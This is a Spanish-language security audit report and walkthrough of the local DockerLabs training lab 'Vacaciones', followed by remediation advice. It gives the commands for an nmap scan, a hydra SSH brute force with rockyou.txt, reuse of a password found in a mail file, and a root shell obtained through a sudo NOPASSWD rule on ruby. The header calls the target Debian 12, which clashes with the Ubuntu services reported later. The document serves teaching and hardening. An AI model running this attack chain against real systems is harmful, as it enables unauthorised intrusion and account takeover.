# Auditoría de seguridad — Laboratorio «Vacaciones» (DockerLabs)

| Campo | Detalle |
|---|---|
| **Objetivo** | `172.17.0.2` (contenedor Docker, Debian GNU/Linux 12 "bookworm") |
| **Laboratorio** | DockerLabs — *Vacaciones* (dificultad: Muy Fácil) |
| **Entorno del auditor** | Kali GNU/Linux Rolling 2026.4 — `192.168.66.130` (gateway Docker: `172.17.0.1`) |
| **Fecha de ejecución** | 23/12/2026 |
| **Autor** | chifay |
| **Alcance** | Auditoría black-box de red sobre `172.17.0.2`: reconocimiento, enumeración web, fuerza bruta de credenciales y escalada de privilegios |
| **Resultado** | **Compromiso total:** acceso SSH como `camilo`, movimiento lateral como `juan` y escalada a `root` |
| **Riesgo global** | **Crítico** |

> **Autorización y ética:** las pruebas se realizaron sobre un laboratorio vulnerable desplegado localmente con fines formativos (DockerLabs), dentro de la red aislada de Docker. No se atacó ningún sistema externo.

---

## Resumen ejecutivo

La máquina objetivo `172.17.0.2` expone únicamente dos servicios: **SSH (22/tcp)** y **HTTP (80/tcp)**. La página web contiene un comentario HTML que revela los nombres de dos usuarios (`juan` y `camilo`) y sugiere la existencia de un «correo». A partir de esa pista se obtuvo acceso completo a la máquina en tres fases:

1. **Fuerza bruta SSH** contra el usuario `camilo` con `hydra` y `rockyou.txt` → contraseña débil `password1`.
2. **Lectura del correo local** de `camilo` → contraseña en texto claro `2k84dicb` para el usuario `juan`.
3. **Escalada de privilegios** abusando de `sudo` con `NOPASSWD` sobre `/usr/bin/ruby` → shell como `root`.

| Fase | Resultado |
|---|---|
| Reconocimiento | 22/tcp OpenSSH 7.6p1 Ubuntu · 80/tcp Apache 2.4.29 (Ubuntu) |
| Enumeración web | Comentario HTML: «De : Juan Para: Camilo , te he dejado un correo es importante...» |
| Fuerza bruta SSH | `camilo:password1` |
| Acceso inicial | `/var/mail/camilo/correo.txt` → contraseña `2k84dicb` |
| Movimiento lateral | `juan:2k84dicb` · `sudo -l` → `(ALL) NOPASSWD: /usr/bin/ruby` |
| Escalada | `sudo /usr/bin/ruby -e 'exec "/bin/sh"'` → `uid=0(root)` |

## Entorno

- **Atacante:** Kali GNU/Linux Rolling
- **Objetivo:** `172.17.0.2` (contenedor Docker; hostname interno `119579bbc277`)
- **Servicios:** OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 · Apache httpd 2.4.29 (Ubuntu)
- **Usuarios identificados:** `juan` (uid 1000), `camilo` (uid 1001), `pedro` (uid 1002)

---

## 1. Reconocimiento

Se realiza un escaneo completo de puertos TCP y un escaneo de versiones sobre los puertos abiertos.

```bash
nmap -p- --min-rate 5000 -T4 -Pn 172.17.0.2
nmap -sV -p22,80 -Pn 172.17.0.2
```

**Resultado:** solo están abiertos el puerto **22/tcp (SSH)** y el **80/tcp (HTTP)**. Las versiones expuestas son OpenSSH 7.6p1 y Apache 2.4.29 sobre Ubuntu.

![Reconocimiento con nmap](evidencias/01_reconocimiento_nmap.png)

## 2. Enumeración web

Se consultan las cabeceras y el contenido del servidor web.

```bash
curl -sI http://172.17.0.2/
curl -s http://172.17.0.2/
```

**Hallazgo:** el código fuente de la página contiene el comentario:

```html
<!-- De : Juan Para: Camilo , te he dejado un correo es importante... -->
```

Esto proporciona dos nombres de usuario válidos (`juan` y `camilo`) y la pista de que existe un correo dirigido a Camilo.

![Pista en el código fuente web](evidencias/02_web_pista_correo.png)

## 3. Fuerza bruta contra SSH

Aprovechando el usuario `camilo` obtenido de la web, se lanza un ataque de diccionario con `hydra` y la wordlist `rockyou.txt` contra el servicio SSH.

```bash
hydra -l camilo -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2 -t 8 -I
```

**Resultado:** credencial válida `camilo:password1` (contraseña muy débil, presente en las primeras posiciones de `rockyou.txt`). El servidor no aplica bloqueo por intentos fallidos ni rate limiting.

![Fuerza bruta SSH con hydra](evidencias/03_fuerza_bruta_hydra.png)

## 4. Acceso inicial y lectura del correo

Con la contraseña obtenida se inicia sesión por SSH como `camilo` y se revisa el buzón local.

```bash
ssh camilo@172.17.0.2          # contraseña: password1
id
ls -la /var/mail/camilo
cat /var/mail/camilo/correo.txt
```

**Hallazgo:** el archivo `/var/mail/camilo/correo.txt` es legible y contiene una contraseña en texto claro:

```text
Hola Camilo,

Me voy de vacaciones y no he terminado el trabajo que me dio el jefe. Por si acaso lo pide, aquí tienes la contraseña: 2k84dicb
```

La contraseña `2k84dicb` pertenece al usuario `juan`. Además, el archivo tiene permisos `644` (`-rw-r--r--`), por lo que cualquier usuario local puede leerlo.

![Acceso como camilo y lectura del correo](evidencias/04_acceso_camilo_correo.png)

## 5. Movimiento lateral y enumeración de privilegios

Se reutiliza la contraseña encontrada para acceder como `juan` y se enumeran sus permisos de `sudo`.

```bash
ssh juan@172.17.0.2            # contraseña: 2k84dicb
id
sudo -l
```

**Hallazgo:** `juan` puede ejecutar `/usr/bin/ruby` como `root` sin contraseña:

```text
User juan may run the following commands on 119579bbc277:
    (ALL) NOPASSWD: /usr/bin/ruby
```

`ruby` es un intérprete que permite ejecutar código arbitrario, por lo que esta regla de sudoers equivale a otorgar una shell de `root`.

![Acceso como juan y sudo -l](evidencias/05_acceso_juan_sudo_l.png)

## 6. Escalada de privilegios a root

Se abusa del binario permitido en sudoers ejecutando una shell a través de Ruby (técnica GTFOBins):

```bash
sudo /usr/bin/ruby -e 'exec "/bin/sh"'
id
whoami
ls -la /root
```

**Resultado:** se obtiene `uid=0(root) gid=0(root) groups=0(root)` y acceso al directorio `/root`, confirmando la escalada completa de privilegios.

![Escalada a root mediante ruby](evidencias/06_escalada_root_ruby.png)

---

## Vulnerabilidades identificadas y recomendaciones

| # | Hallazgo | Impacto | Recomendación |
|---|---|---|---|
| 1 | Fuga de usuarios válidos (`juan`, `camilo`) y pista de correo en un comentario HTML | Enumeración de cuentas y guía para el atacante | Eliminar comentarios y archivos de desarrollo del código en producción; no exponer nombres de usuario reales |
| 2 | Contraseña SSH débil (`password1`) y ausencia de mitigación contra fuerza bruta | Acceso no autorizado a la cuenta de `camilo` | Política de contraseñas robustas, deshabilitar autenticación por contraseña (usar claves SSH), `fail2ban`/rate limiting y bloqueo de cuentas |
| 3 | Credencial en texto claro dentro de `/var/mail/camilo/correo.txt`, con permisos `644` | Robo de credenciales y movimiento lateral a `juan` | No almacenar contraseñas en texto plano ni en correos; usar gestor de secretos; permisos `600`/`700` en buzones; rotar credenciales |
| 4 | Regla `sudoers`: `(ALL) NOPASSWD: /usr/bin/ruby` | Escalada directa a `root` mediante un intérprete | Eliminar `NOPASSWD`; aplicar mínimo privilegio; permitir únicamente comandos concretos y seguros (evitar intérpretes como `ruby`, `python`, `perl`); revisar con `visudo` |
| 5 | Software obsoleto: Ubuntu 18.04, OpenSSH 7.6p1, Apache 2.4.29 | Exposición a vulnerabilidades conocidas y falta de soporte | Actualizar la imagen base y los servicios; aplicar parches de seguridad y hardening |
| 6 | Buzón `/var/mail/camilo` accesible y archivo `correo.txt` legible por todos los usuarios locales (`644`) | Divulgación de información sensible entre usuarios | Restringir el directorio a `700` y los archivos a `600`; separar buzones por usuario |

